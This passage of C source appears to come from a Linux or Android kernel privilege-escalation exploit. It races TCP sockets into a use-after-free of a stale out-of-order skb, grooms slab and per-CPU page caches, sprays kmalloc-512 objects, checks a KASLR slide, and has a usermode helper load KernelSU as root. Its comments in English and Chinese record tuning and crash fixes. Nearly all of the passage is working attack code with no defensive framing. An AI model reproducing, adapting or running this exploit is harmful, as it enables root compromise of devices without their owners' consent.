				full_cleanup_safe_final_gate_miss(stage, old_cpu,
								  morph_cpu, v_cpu,
								  q_cpu, false);
				return false;
			}
		}
		if (pool_donor != 0) {
			error_number = full_drain_guards_reverse(
				g_flush_pool, 0U, pool_donor);
			if (error_number != 0)
				distinct_quarantine("pool donor drain failed", false);
			g_flush_live_start = pool_donor;
			fprintf(stderr, "POOL_DONOR_DRAINED slot=%u count=%u\n",
				port_slot, pool_donor);
		}
		pcp_prime_prepare();
		anon_fake_prepare();
	}
	g_flush_stage = stage;
	g_flush_qcpu = q_cpu;
	distinct_dual_flush_hook = flush_rearm_hook;
	distinct_dual_qslot_hook = qslot_probe_hook;
	distinct_dual_qslot_release_hook = qslot_release_hook;

	error_number = distinct_run_dual_race(&config, filter, old_cpu, morph_cpu,
					      v_cpu, q_cpu, &stage->race);
	distinct_dual_flush_hook = NULL;
	distinct_dual_qslot_hook = NULL;
	distinct_dual_qslot_release_hook = NULL;
	g_flush_stage = NULL;
	if (error_number != 0) {
		decoy_discard(&stage->decoys);
		full_cleanup_safe_final_gate_miss(stage, old_cpu, morph_cpu, v_cpu,
						  q_cpu, false);
		if (stopping())
			distinct_quarantine("deadline during final gate", false);
		return false;
	}
	if (!stage->race.hazardous) {
		/* distinct_run_dual_race returns 0 only on hazardous root; treat
		 * a non-hazardous success defensively as a safe miss. */
		decoy_discard(&stage->decoys);
		full_cleanup_safe_final_gate_miss(stage, old_cpu, morph_cpu, v_cpu,
						  q_cpu, false);
		return false;
	}
	stage->gate = true;
	fprintf(stderr, "FINALMARK root slot=%u\n", port_slot);

	/* Protect the just-freed stale skb2 slot before any slow work.  The
	 * old send path freed it on old_cpu; while its slab is still q_cpu's
	 * frozen active slab, the free lands on the slab freelist and the
	 * first post-gate guard arm below captures it as a live guard skb.
	 * Arm the post-gate guards first (no qtail guard fill: keeping free
	 * slots in the slab prevents old_cpu's free from parking a full
	 * unfrozen slab on old_cpu's cpu_partial list). */
	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("post-guard CPU migration failed", false);
	error_number = full_arm_guards(stage->guards, FULL_PRE_GUARD_COUNT, FULL_GUARD_COUNT);
	if (error_number != 0)
		distinct_quarantine("post-guard arm failed", false);
	stage->post_armed = true;
	fprintf(stderr, "ROOT_ARMED slot=%u\n", port_slot);
	if (slabinfo_read("skbuff_fclone_cache", &fclone_pre) == 0)
		have_fclone_pre = true;

	/* Close old_fd/Q immediately after post-gate guards, BEFORE any
	 * slow work such as the early decoy allocation below, so Q's
	 * retransmit timer cannot touch the victim's stale OOO tree. */

	/* Abort the old lane socket early: its peer-side child on the victim
	 * can still hold a live OOO skb in the target fclone slab, and that
	 * object must be released before the final post-gate drain empties the
	 * stale slab. */
	if (stage->race.old_fd >= 0) {
		if (setsockopt(stage->race.old_fd, SOL_SOCKET, SO_LINGER,
			       &abortive, sizeof(abortive)) != 0)
			distinct_quarantine("final old linger setup failed",
					    false);
		(void)close(stage->race.old_fd);
		stage->race.old_fd = -1;
	}
	/* The morphed victim no longer accepts (accept4 returns EINVAL), so
	 * there is no accept queue to drain here; closing old_fd above drops
	 * the peer-side child directly. */

	/* Close Q immediately after arming the post-gate guards.  Keeping Q
	 * open leaves its unacked data (and TCP retransmit timer) alive while
	 * the victim OOO root still points at freed/reclaimed nodes; a
	 * retransmitted segment can then run tcp_data_queue_ofo() on the stale
	 * tree and overwrite out_of_order_queue.rb_node (18:19 panic). */
	if (setsockopt(stage->race.q_fd, SOL_SOCKET, SO_LINGER, &abortive,
		       sizeof(abortive)) != 0)
		distinct_quarantine("final Q linger setup failed", false);
	if (close(stage->race.q_fd) != 0) {
		stage->race.q_fd = -1;
		distinct_quarantine("final Q close failed", false);
	}
	stage->race.q_fd = -1;
	stage->q_freed = true;
	fprintf(stderr, "ROOT_CLOSED slot=%u\n", port_slot);

	/* Safety net for the cross-CPU free: if the stale slab was full and
	 * unfrozen when old_cpu freed the skb2, SLUB parked it on old_cpu's
	 * per-CPU partial list, invisible to q_cpu.  Allocate the early
	 * decoy-B slice on old_cpu now (after Q is already closed) so those
	 * slabs are swept into valid one-node OOO decoy skbs (fail-closed
	 * safe miss). */
	if (stage->decoys.count != 0) {
		decoy_early_end = DECOY_EARLY_OLD_PAIRS;
		if (decoy_early_end > stage->decoys.count)
			decoy_early_end = stage->decoys.count;
		decoy_alloc_b_range(&stage->decoys, 0U, decoy_early_end,
				    old_cpu);
		error_number = pin_current_thread(q_cpu);
		if (error_number != 0)
			distinct_quarantine("early decoy CPU restore failed",
					    false);
		fprintf(stderr, "DECOY_EARLY old_cpu=%d pairs=%u\n",
			old_cpu, decoy_early_end);
	}

	error_number = full_drain_guards(stage->guards, 0U, FULL_FIRST_DRAIN_COUNT);
	if (error_number != 0)
		distinct_quarantine("first 448 guard drain failed", false);
	/* Drain only the per-attempt topup guards on q_cpu; the large
	 * initial flush pool stays live for the next stage and is not part
	 * of the stale slab (every attempt armed a fresh topup batch last).
	 * The stale node's slab still holds live post-gate guards, so its
	 * page cannot be discarded until the reverse post-gate drain. */
	if (stage->flush_armed) {
		error_number = full_drain_topup_guards();
		if (error_number != 0)
			distinct_quarantine("topup guard drain failed", false);
		stage->flush_armed = false;
	}
	/* Drain the reserved pre-guards (older slabs, no stale node); their
	 * freed pages land below the stale page in the PCP order-2 list. */
	fprintf(stderr, "ROOT_DRAINS1 slot=%u\n", port_slot);
	error_number = full_reclaim_reserved_guards(stage->guards, reclaim_cpus);
	if (error_number != 0)
		distinct_quarantine("reserved guard reclaim failed", false);
	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("post-gate drain CPU migration failed", false);
	{
		unsigned int post_spray = spray_post_drain_count();
		unsigned int pre_spray = SPRAY_PER_CPU - post_spray;

		/* Pre-fire the bulk of the q_cpu spray before the post-gate
		 * drain.  This consumes any pre-existing free kmalloc-512
		 * objects (including background-released ones) while the stale
		 * fclone slab is still live, so the post-drain spray chunks
		 * below immediately request new slabs from q_cpu's PCP. */
		if (pre_spray != 0U) {
			error_number = spray_fire_cpu_range(0U, 0U,
							   pre_spray);
			if (error_number != 0) {
				fprintf(stderr,
					"SPRAY_PRE_FIRE_FAILED errno=%d\n",
					error_number);
				distinct_quarantine("spray pre-fire failed",
						    false);
			}
		}
		fprintf(stderr, "SPRAY_PRE_FIRE pre=%u post=%u\n",
			pre_spray, post_spray);
		if (slabinfo_read("kmalloc-512", &k512_pre) == 0)
			have_k512_pre = true;
		/* Fault anonymous pages on q_cpu immediately before the
		 * forward post-gate drain to lower pcp->count.  The faults
		 * allocate MOVABLE order-0 pages from q_cpu's PCP and do not
		 * touch the UNMOVABLE order-2 list, but they remove the
		 * order-0 MOVABLE pages that make up most of pcp->count, so
		 * freeing the stale slab's order-2 page a few microseconds
		 * later cannot trip free_pcppages_bulk() and push the stale
		 * page to buddy (where it may coalesce and become unreachable
		 * to both the kmalloc-512 spray and the decoy allocations).
		 * PCP_PREP_MB=0 keeps the old disabled behavior. */
		pcp_prep_qcpu();
		pcp_prime_fire();
		fprintf(stderr, "ROOT_PCP slot=%u\n", port_slot);

	}

	/* Forward-drain the post-gate guards so the stale node's slab (which
	 * owns the earliest post-gate guard indices) empties first and is
	 * evicted from q_cpu's cpu_partial list to the order-2 PCP by the
	 * following four slab transitions instead of staying frozen there as
	 * the newest partial slab.  Free five slabs' worth (160 guards),
	 * then immediately fire the mid spray chunk to consume the discarded
	 * order-2 page while it is within a few pages of the PCP head. */
	error_number = full_drain_guards(stage->guards, FULL_PRE_GUARD_COUNT,
					 FULL_PRE_GUARD_COUNT +
					 POST_GUARD_EVICT_PAIRS);
	if (error_number != 0)
		distinct_quarantine("post-gate evict drain failed", false);
	fprintf(stderr, "ROOT_FWD1 slot=%u\n", port_slot);
	{
		unsigned int post_spray = spray_post_drain_count();
		unsigned int pre_spray = SPRAY_PER_CPU - post_spray;
		unsigned int mid_spray = post_spray / 2U;

		if (mid_spray != 0U) {
			error_number = spray_fire_cpu_range(
				0U, pre_spray, pre_spray + mid_spray);
			if (error_number != 0) {
				fprintf(stderr,
					"SPRAY_MID_FAILED errno=%d\n",
					error_number);
				distinct_quarantine("spray mid fire failed",
						    false);
			}
		}
		fprintf(stderr, "ROOT_MID slot=%u\n", port_slot);
		/* Re-prime pcp->free_count after the mid spray's PCP
		 * allocations halved it, so an order-2 discard during the
		 * tail drain still triggers free_high and drains its PCP
		 * list to buddy. */
		pcp_prime_fire_idx(1);
		/* Drain the remaining post-gate guards forward as well.  A
		 * live post-gate guard left in the stale slot at purge time is
		 * not an OOO node (its rbnode union holds next/prev/dev), so
		 * no post-gate guard may stay armed across the purge. */
		error_number = full_drain_guards(
			stage->guards, FULL_PRE_GUARD_COUNT +
			POST_GUARD_EVICT_PAIRS, FULL_GUARD_COUNT);
		if (error_number != 0)
			distinct_quarantine("post-gate tail drain failed",
					    false);
		stage->guards_drained = true;
		fprintf(stderr, "ROOT_FWD2 slot=%u\n", port_slot);
		{
			const char *ps = getenv("PRE_SPRAY_SLEEP_US");

			if (ps && ps[0]) {
				useconds_t delay_us =
					(useconds_t)strtoul(ps, NULL, 0);

				if (delay_us != 0)
					usleep(delay_us);
			}
		}
		if (pre_spray + mid_spray < SPRAY_PER_CPU) {
			error_number = spray_fire_cpu_range(
				0U, pre_spray + mid_spray, SPRAY_PER_CPU);
			if (error_number != 0) {
				fprintf(stderr, "SPRAY_FIRE_FAILED errno=%d\n",
					error_number);
				distinct_quarantine("spray fire failed",
						    false);
			}
		}
		anon_fake_spray();
		fprintf(stderr, "ROOT_POST slot=%u\n", port_slot);
		if (slabinfo_read("skbuff_fclone_cache", &fclone_post) == 0)
			have_fclone_post = true;
		if (stage->decoys.count != 0) {
			uint64_t df_t0 = monotonic_ns();
			unsigned int ds;

			ds = decoy_fire_b_split(&stage->decoys, q_cpu,
						decoy_early_end);
			fprintf(stderr,
				"DECOY_FIRE stage=BC slot=%u pairs=%u sent=%u ooo=%u err_pairs=%u incomplete=%d incomplete_n=%u us=%llu\n",
				port_slot, stage->decoys.count, ds,
				stage->decoys.ooo,
				stage->decoys.err_pairs,
				stage->decoys.incomplete ? 1 : 0,
				stage->decoys.incomplete_count,
				(unsigned long long)((monotonic_ns() - df_t0) / 1000U));
			if (ds != stage->decoys.count ||
			    stage->decoys.ooo < stage->decoys.count ||
			    stage->decoys.err_pairs != 0U ||
			    stage->decoys.incomplete) {
				fprintf(stderr,
					"DECOY_INCOMPLETE slot=%u sent=%u/%u ooo=%u err=%u incomplete=%u; abandoning victim without purge\n",
					port_slot, ds,
					stage->decoys.count,
					stage->decoys.ooo,
					stage->decoys.err_pairs,
					stage->decoys.incomplete_count);
				decoy_park(&stage->decoys);
				diag_abandon_after_spray_miss(stage);
				spray_teardown();
				distinct_quarantine("decoy incomplete",
						    false);
			}
		}
	}
	fprintf(stderr, "ROOT_DECOY slot=%u\n", port_slot);
	/* Only q_cpu holds the stale fclone page. */
	stage->sprayed = true;
	fprintf(stderr, "SPRAY_FIRED workers=%u\n", SPRAY_TOTAL);

	/* Count-level diagnostics only (never gate the purge on them). */
	if (have_fclone_pre || have_fclone_post || have_k512_pre) {
		bool have_k512_post = slabinfo_read("kmalloc-512",
						    &k512_post) == 0;
		bool fclone_dropped = false;
		bool k512_grew = false;
		int ok = 0;

		if (have_fclone_pre && have_fclone_post) {
			fclone_dropped =
				fclone_post.slabs < fclone_pre.slabs ||
				(fclone_pre.objperslab != 0 &&
				 fclone_post.num_objs + fclone_pre.objperslab <=
				 fclone_pre.num_objs);
		}
		if (have_k512_pre && have_k512_post) {
			k512_grew = k512_post.slabs > k512_pre.slabs &&
				k512_post.active_objs > k512_pre.active_objs;
		}
		if (have_fclone_pre && have_fclone_post &&
		    have_k512_pre && have_k512_post &&
		    fclone_dropped && k512_grew)
			ok = 1;
		g_slab_gate_verdict = ok;
		fprintf(stderr,
			"SLABGATE slot=%u attempt=%u fclone_pre=%s/%lu/%lu/%lu fclone_post=%s/%lu/%lu/%lu k512_pre=%s/%lu/%lu/%lu k512_post=%s/%lu/%lu/%lu dropped=%d grew=%d verdict=%s\n",
			port_slot, stage->race.attempt,
			have_fclone_pre ? "ok" : "na",
			fclone_pre.active_objs, fclone_pre.num_objs,
			fclone_pre.slabs,
			have_fclone_post ? "ok" : "na",
			fclone_post.active_objs, fclone_post.num_objs,
			fclone_post.slabs,
			have_k512_pre ? "ok" : "na",
			k512_pre.active_objs, k512_pre.num_objs, k512_pre.slabs,
			have_k512_post ? "ok" : "na",
			k512_post.active_objs, k512_post.num_objs,
			k512_post.slabs,
			fclone_dropped ? 1 : 0, k512_grew ? 1 : 0,
			ok ? "OK" : "MISS");
	}

	{
		int vr = diag_prepurge(stage->race.victim_fd,
				       port_slot >= 11U ? 1 : 0, port_slot,
				       stage->race.attempt);

		if (vr == 0) {
			fprintf(stderr,
				"VERIFY_MISS slot=%u attempt=%u; abandoning victim without purge\n",
				port_slot, stage->race.attempt);
			/* The victim was not purged, so a decoy skb may still
			 * be referenced by the abandoned victim's stale OOO
			 * root.  Park the decoy sockets in the keepers instead
			 * of closing a potentially dangling decoy rx tree. */
			decoy_park(&stage->decoys);
			bump_flush_pool();
			diag_abandon_after_spray_miss(stage);
			/* Keep the sprayed txopt sockets alive: closing them
			 * frees 32768 kmalloc-512 objects through kfree_rcu and
			 * pollutes the next retry's reclaim window. */
			spray_retire();
			if (spray_prepare(reclaim_cpus) != 0)
				distinct_quarantine("spray reprepare failed",
						    false);
			return false;
		}
		if (vr < 0) {
			decoy_park(&stage->decoys);
			pause_retain("verify_error");
		}
		if (vr == 2) {
			fprintf(stderr,
				"VERIFY_REQUIRED slot=%u attempt=%u; refusing unverified purge\n",
				port_slot, stage->race.attempt);
			decoy_park(&stage->decoys);
			pause_retain("verify_required");
		}
	}

	fprintf(stderr, "PURGE_READY stage=%u slot=%u attempt=%u\n",
		port_slot >= 11U ? 2U : 1U, port_slot, stage->race.attempt);
	if (connect(stage->race.victim_fd, &unspecified, sizeof(unspecified)) != 0)
		distinct_quarantine("final natural V stale purge failed", false);
	stage->stale_purged = true;
	fprintf(stderr, "PURGE_DONE stage=%u slot=%u attempt=%u\n",
		port_slot >= 11U ? 2U : 1U, port_slot, stage->race.attempt);
	if (__atomic_load_n(&g_qslot_held, __ATOMIC_ACQUIRE) != 0) {
		error_number = full_drain_qslot_held();
		if (error_number != 0)
			fprintf(stderr,
				"QSLOT_HELD_DRAIN_FAILED errno=%d\n",
				error_number);
	}
	{
		/* 1.95: PURGE_DONE → 下一阶段 TRIGGERED 这段 1.94 日志里仍是
		 * 39.3ms（B）/ 40.5ms（C），三段都没打点：qslot held 抽干、
		 * pcp_release_qcpu()（64MB MADV_DONTNEED 释放 16384 页）、
		 * close_stage_guards()（1648 对 / 3296 个 fd）、再加主循环里的
		 * decoy_dispose_after_purge（已加 DECOY_DISPOSE 打点）。先量
		 * 出来再决定动哪一段。 */
		uint64_t t_q = monotonic_ns();
		uint64_t t_p, t_g;

		/* 2.0 回退 1.99 的「guards 关闭丢后台线程 + 与 pcp 释放并行」：
		 * 1.99 在 Stage C slot 11 的 ROOT_FWD1 处 panic。并行的另一个
		 * 线程在关 fd 时会在非 q_cpu 上大量释放 socket 对象，被塞进
		 * 各 CPU 的 slab partial 链，打乱下一 stage 的「干净 fclone 页」
		 * 假设。恢复 1.98 的串行顺序。 */
		pcp_release_qcpu();
		t_p = monotonic_ns();
		close_stage_guards(stage);
		t_g = monotonic_ns();
		fprintf(stderr,
			"POSTPURGE pcp_us=%llu guards_us=%llu\n",
			(unsigned long long)((t_p - t_q) / 1000U),
			(unsigned long long)((t_g - t_p) / 1000U));
	}
	return true;
}

/* ------------------------------------------------------------------ main */

static void release_large_buffers(void)
{
	unsigned int i;

	if (g_anon_fake_buf != NULL) {
		(void)madvise(g_anon_fake_buf, g_anon_fake_len, MADV_DONTNEED);
		(void)munmap(g_anon_fake_buf, g_anon_fake_len);
		g_anon_fake_buf = NULL;
		g_anon_fake_len = 0;
	}
	if (g_pcp_prep_buf != NULL) {
		(void)madvise(g_pcp_prep_buf, g_pcp_prep_len, MADV_DONTNEED);
		(void)munmap(g_pcp_prep_buf, g_pcp_prep_len);
		g_pcp_prep_buf = NULL;
		g_pcp_prep_len = 0;
	}
	for (i = 0; i < 2; i++) {
		if (g_prime_buf[i] != NULL) {
			(void)madvise(g_prime_buf[i], g_prime_len[i],
				      MADV_DONTNEED);
			(void)munmap(g_prime_buf[i], g_prime_len[i]);
			g_prime_buf[i] = NULL;
			g_prime_len[i] = 0;
		}
		if (g_prime_pipe_rd[i] >= 0) {
			(void)close(g_prime_pipe_rd[i]);
			g_prime_pipe_rd[i] = -1;
		}
		if (g_prime_pipe_wr[i] >= 0) {
			(void)close(g_prime_pipe_wr[i]);
			g_prime_pipe_wr[i] = -1;
		}
	}
}

static void release_safe_pools(void)
{
	unsigned int i;

	release_large_buffers();
	distinct_storm_cleanup();
	predrain_destroy(&g_persistent_drain);
	spray_close_all();
	/* Priming pairs are ordinary loopback TCP sockets used to keep the
	 * primed fclone slab populated during a race attempt; they are safe
	 * to close once the process is parking for good. */
	prime_slab_release();
	if (g_flush_pool != NULL) {
		for (i = 0; i < g_flush_pool_count; i++) {
			if (g_flush_pool[i].tx >= 0)
				(void)close(g_flush_pool[i].tx);
			if (g_flush_pool[i].rx >= 0)
				(void)close(g_flush_pool[i].rx);
			g_flush_pool[i].tx = -1;
			g_flush_pool[i].rx = -1;
		}
		free(g_flush_pool);
		g_flush_pool = NULL;
		g_flush_pool_count = 0;
		g_flush_armed = 0;
	}
	if (g_topup_pool != NULL) {
		for (i = 0; i < g_topup_pool_count; i++) {
			if (g_topup_pool[i].tx >= 0)
				(void)close(g_topup_pool[i].tx);
			if (g_topup_pool[i].rx >= 0)
				(void)close(g_topup_pool[i].rx);
			g_topup_pool[i].tx = -1;
			g_topup_pool[i].rx = -1;
		}
		free(g_topup_pool);
		g_topup_pool = NULL;
		g_topup_pool_count = 0;
		g_topup_armed = 0;
	}
	full_scm_pool_release();
	pageu_pin_release();
}

/* Final teardown after the UMH marker: the exploit is finished, the only
 * thing left is to drop ~70k descriptors (predrain 20k, spares 8k,
 * spray 24k, flush pool 8k, storm timers 6k, ...).  The serial version
 * measured 0.29 s of pure close() time; do it in parallel on the CPUs in
 * our affinity mask.  Everything hazardous is parked in the keeper
 * processes, so these pools are safe to drop in any order. */
static void release_safe_pools_parallel(void)
{
	unsigned int total = 0, pos = 0, i;
	int *fds;

	total += (unsigned int)g_storm_count;
	if (spray_fds_live)
		total += (unsigned int)SPRAY_TOTAL;
	total += (unsigned int)retired_spray_count;
	total += g_persistent_drain.n + g_persistent_drain.nspares;
	total += (unsigned int)g_flush_pool_count * 2U;
	total += (unsigned int)g_topup_pool_count * 2U;
	total += (unsigned int)prime_slab_pair_count * 2U;
	total += (unsigned int)g_scm_pool.pair_count * 2U + 1U;
	total += 6U;
	fds = malloc((total ? total : 1U) * sizeof(int));
	if (fds == NULL) {
		release_safe_pools();
		return;
	}
	for (i = 0; i < (unsigned int)g_storm_count; i++)
		fds[pos++] = g_storm_fds[i];
	if (spray_fds_live)
		for (i = 0; i < (unsigned int)SPRAY_TOTAL; i++)
			fds[pos++] = spray_fds[i];
	for (i = 0; i < (unsigned int)retired_spray_count; i++)
		fds[pos++] = retired_spray_fds[i];
	for (i = 0; i < g_persistent_drain.n; i++)
		fds[pos++] = g_persistent_drain.fds[i];
	for (i = 0; i < g_persistent_drain.nspares; i++)
		fds[pos++] = g_persistent_drain.spares[i];
	for (i = 0; i < (unsigned int)g_flush_pool_count; i++) {
		fds[pos++] = g_flush_pool[i].tx;
		fds[pos++] = g_flush_pool[i].rx;
	}
	for (i = 0; i < (unsigned int)g_topup_pool_count; i++) {
		fds[pos++] = g_topup_pool[i].tx;
		fds[pos++] = g_topup_pool[i].rx;
	}
	for (i = 0; i < (unsigned int)prime_slab_pair_count; i++) {
		fds[pos++] = prime_slab_pairs[i][0];
		fds[pos++] = prime_slab_pairs[i][1];
	}
	for (i = 0; i < (unsigned int)g_scm_pool.pair_count; i++) {
		fds[pos++] = g_scm_pool.pairs[i][0];
		fds[pos++] = g_scm_pool.pairs[i][1];
	}
	fds[pos++] = g_scm_pool.pass_fd;
	fds[pos++] = g_prime_pipe_rd[0];
	fds[pos++] = g_prime_pipe_rd[1];
	fds[pos++] = g_prime_pipe_wr[0];
	fds[pos++] = g_prime_pipe_wr[1];
	fds[pos++] = g_pageu_pin_pipe[0];
	if (pos > 0)
		close_fds_parallel(fds, pos);
	free(fds);
}

static void pause_retain(const char *why)
{
	/* Ignore catchable signals before touching pools: a signal arriving
	 * mid-cleanup would terminate the process with hazardous descriptors
	 * still in its fd table.  Release harmless fd/slab pools before
	 * parking; keep only hazardous race descriptors open so no dangling
	 * OOO tree is purged.  Error paths fail-stop automatically (exit
	 * non-zero) once every remaining socket is confirmed held by the
	 * detached keepers; success/leak-only manual modes still park. */
	park_ignore_catchable_signals();
	release_safe_pools();
	fprintf(stderr, "PAUSE_RETAIN %s\n", why);
	fflush(NULL);
	if (strcmp(why, "umh_done") != 0 && strcmp(why, "leak_only") != 0 &&
	    keeper_available() &&
	    keeper_hold_all_sockets() == 0 &&
	    g_keeper_hold_failures == 0U) {
		fprintf(stderr, "FAILSTOP reason=%s rc=4\n", why);
		fflush(stdout);
		fflush(stderr);
		_exit(4);
	}
	for (;;)
		pause();
}

static void wait_for_marker_or_pause(const char *path, unsigned int seconds)
{
	unsigned int i;
	unsigned int loops = seconds * 1000U;

	for (i = 0; i < loops; i++) {
		if (access(path, R_OK) == 0)
			return;
		usleep(1000);
	}
	fprintf(stderr, "GATE_TIMEOUT %s\n", path);
	pause_retain("gate_timeout");
}

static int marker_contains(const char *path, const char *needle)
{
	FILE *f = fopen(path, "re");
	char line[2048];
	int found = 0;

	if (f == NULL)
		return 0;
	while (fgets(line, sizeof(line), f) != NULL) {
		if (strstr(line, needle) != NULL) {
			found = 1;
			break;
		}
	}
	fclose(f);
	return found;
}

static pid_t marker_helper_pid(const char *path)
{
	FILE *f = fopen(path, "re");
	char line[512];
	pid_t pid = -1;

	if (f == NULL)
		return -1;
	while (fgets(line, sizeof(line), f) != NULL) {
		int p = -1;

		if (sscanf(line, "KSU_HELPER_START pid=%d", &p) == 1 &&
		    p > 0) {
			pid = (pid_t)p;
			break;
		}
	}
	fclose(f);
	return pid;
}

/* A helper still running is uid 0 while we run as the app uid, so kill(0)
 * returns EPERM; ESRCH means it exited and was reaped by kthreadd. */
static int helper_process_alive(pid_t pid)
{
	if (pid <= 0)
		return 1;
	if (kill(pid, 0) == 0)
		return 1;
	return errno != ESRCH;
}

/* The helper creates the marker at startup and only finishes the KernelSU
 * late-load later.  Loading kernelsu.ko switches SELinux to enforcing,
 * which can deny the u:r:kernel:s0 helper further writes to the app-private
 * marker, leaving it truncated after LATE_LOAD_BEGIN even though the helper
 * finished.  Wait for the terminal line, or for the helper PID to exit
 * after late-load started; the caller then infers late-load success from
 * the enforcing state. */
static int wait_for_helper_done(const char *path, unsigned int seconds)
{
	unsigned int i;
	unsigned int loops = seconds * 500U;
	pid_t pid = -1;

	for (i = 0; i < loops; i++) {
		if (marker_contains(path, "KSU_HELPER_DONE") ||
		    marker_contains(path, "RESULT=KSUD_MISSING"))
			return 0;
		if (pid < 0)
			pid = marker_helper_pid(path);
		if (pid > 0 && marker_contains(path, "LATE_LOAD_BEGIN") &&
		    !helper_process_alive(pid)) {
			fprintf(stderr,
				"UMH_HELPER_EXITED_EARLY pid=%d marker=%s (checking enforce)\n",
				(int)pid, path);
			return 1;
		}
		usleep(2000);
	}
	fprintf(stderr, "GATE_TIMEOUT helper_done %s\n", path);
	return -1;
}

static int run_selftest(const char *helper_path, const char *marker_path)
{
	struct predrain_ctx pc;
	int cpus[FULL_RECLAIM_CPU_COUNT] = { 0, 1, 2, 3 };
	uint64_t P = 0xffffff8000123000ULL;
	cpu_set_t self_allowed;
	int rc;

	if (sched_getaffinity(0, sizeof(self_allowed), &self_allowed) == 0) {
		int ci, picked = 0;
		for (ci = 0; ci < CPU_SETSIZE && picked < FULL_RECLAIM_CPU_COUNT; ci++) {
			if (CPU_ISSET(ci, &self_allowed))
				cpus[picked++] = ci;
		}
	}
	raise_nofile_limit();
	fprintf(stderr, "SELFTEST begin workers=%u\n", SPRAY_TOTAL);
	{
		uint64_t sl = 0;
		uint64_t ops = g_prof.sym_user_page_pipe_buf_ops;
		uint64_t base = g_prof.sym_anon_pipe_buf_ops;
		uint64_t sample_slide = UINT64_C(0x14dc800000);

		if (!distinct_validate_slide(ops + sample_slide, &sl) ||
		    sl != sample_slide) {
			fprintf(stderr, "SELFTEST slide sample accepted? failed\n");
			return 1;
		}
		if (distinct_validate_slide(ops + g_prof.slide_min - g_prof.slide_align, &sl) ||
		    distinct_validate_slide(ops + g_prof.slide_min + 0x1000, &sl) ||
		    distinct_validate_slide(ops + g_prof.slide_max, &sl)) {
			fprintf(stderr, "SELFTEST slide bounds check failed\n");
			return 1;
		}
		/* The pre-adaptation code used the anon ops address as base
		 * when vmsplice was in use; that must now be rejected. */
		(void)base;
	}
	{
		unsigned int ai;
		uint32_t addr;

		for (ai = 0; ai < 4U; ai++) {
			addr = ntohl(decoy_alias_addr(ai));
			if ((addr & 0xffffff00U) != 0x7f000000U ||
			    (addr & 0xffU) < 2U || (addr & 0xffU) > 250U) {
				fprintf(stderr,
					"SELFTEST decoy alias invalid=0x%08x\n",
					addr);
				return 1;
			}
		}
	}
	memset(&pc, 0, sizeof(pc));
	rc = predrain_prepare(&pc);
	if (rc) {
		fprintf(stderr, "SELFTEST predrain_prepare rc=%d\n", rc);
		return 1;
	}
	rc = predrain_topup(&pc);
	predrain_destroy(&pc);
	if (rc) {
		fprintf(stderr, "SELFTEST predrain_topup rc=%d\n", rc);
		return 1;
	}
	rc = build_fake_ctl(0, 0, P);
	if (rc) {
		fprintf(stderr, "SELFTEST fake_ctl B rc=%d\n", rc);
		return 1;
	}
	rc = build_fake_ctl(0, 1, P);
	if (rc) {
		fprintf(stderr, "SELFTEST fake_ctl C rc=%d\n", rc);
		return 1;
	}
	rc = build_controlled_page(pageU, 0, P, helper_path, marker_path);
	if (rc) {
		fprintf(stderr, "SELFTEST controlled_page rc=%d\n", rc);
		return 1;
	}
	rc = spray_prepare(cpus);
	if (rc) {
		fprintf(stderr, "SELFTEST spray_prepare rc=%d\n", rc);
		return 1;
	}
	rc = build_fake_ctl(0, 1, P);
	if (rc == 0)
		rc = spray_fire();
	spray_teardown();
	if (rc) {
		fprintf(stderr, "SELFTEST spray_fire rc=%d\n", rc);
		return 1;
	}
	{
		int scm_added = full_scm_pool_ensure(64U);

		if (scm_added != 64 || g_scm_pool.messages != 64U ||
		    g_scm_pool.pair_count == 0U) {
			fprintf(stderr,
				"SELFTEST scm_drain added=%d total=%u pairs=%u err=%d\n",
				scm_added, g_scm_pool.messages,
				g_scm_pool.pair_count, g_scm_pool.last_error);
			full_scm_pool_release();
			return 1;
		}
		full_scm_pool_release();
	}
	{
		struct decoy_set ds;
		unsigned int dc;

		memset(&ds, 0, sizeof(ds));
		dc = decoy_prepare(&ds, NULL, 0);
		if (dc < 100U) {
			fprintf(stderr, "SELFTEST decoy_prepare dc=%u\n", dc);
			decoy_discard(&ds);
			return 1;
		}
		if (getenv("DECOY_SELFTEST_FULL") != NULL ||
		    getenv("DECOY_WINDOW_TEST") != NULL) {
			unsigned int las = decoy_arm_l(&ds, 0);
			unsigned int lbs = decoy_fire_b(&ds, 0);

			fprintf(stderr,
				"SELFTEST decoy_full arm=%u fire=%u ooo=%u incomplete=%u incomplete_n=%u\n",
				las, lbs, ds.ooo, ds.incomplete ? 1U : 0U,
				ds.incomplete_count);
			decoy_close_clean(&ds);
			return 0;
		}
		decoy_discard(&ds);
	}
	{
		struct decoy_set ds;
		unsigned int dc, dsent;

		memset(&ds, 0, sizeof(ds));
		setenv("DECOY_PAIRS", "64", 1);
		dc = decoy_prepare(&ds, NULL, 0);
		unsetenv("DECOY_PAIRS");
		if (dc == 0U || dc > 64U) {
			fprintf(stderr, "SELFTEST decoy_lb prep dc=%u\n", dc);
			decoy_discard(&ds);
			return 1;
		}
		dsent = decoy_arm_l(&ds, 0);
		if (dsent != dc) {
			fprintf(stderr,
				"SELFTEST decoy_lb arm sent=%u/%u\n",
				dsent, dc);
			decoy_close_clean(&ds);
			return 1;
		}
		dsent = decoy_fire_b(&ds, 0);
		if (dsent != dc || ds.incomplete || ds.ooo < dc) {
			fprintf(stderr,
				"SELFTEST decoy_lb fire sent=%u/%u ooo=%u incomplete=%d\n",
				dsent, dc, ds.ooo, ds.incomplete ? 1 : 0);
			decoy_close_clean(&ds);
			return 1;
		}
		fprintf(stderr,
			"SELFTEST decoy_lb ok pairs=%u ooo=%u\n", dc, ds.ooo);
		decoy_close_clean(&ds);
	}
	{
		struct decoy_set ds;
		unsigned int dc, early, dsent;
		int focus_cpu, early_cpu;

		memset(&ds, 0, sizeof(ds));
		setenv("DECOY_PAIRS", "64", 1);
		dc = decoy_prepare(&ds, NULL, 0);
		unsetenv("DECOY_PAIRS");
		if (dc < 16U || dc > 64U) {
			fprintf(stderr, "SELFTEST decoy_split prep dc=%u\n",
				dc);
			decoy_discard(&ds);
			return 1;
		}
		focus_cpu = ds.cpus[0];
		early_cpu = ds.ncpu > 1 ? ds.cpus[1] : ds.cpus[0];
		if (decoy_arm_l(&ds, focus_cpu) != dc) {
			fprintf(stderr,
				"SELFTEST decoy_split arm failed\n");
			decoy_close_clean(&ds);
			return 1;
		}
		early = dc / 4U;
		decoy_alloc_b_range(&ds, 0U, early, early_cpu);
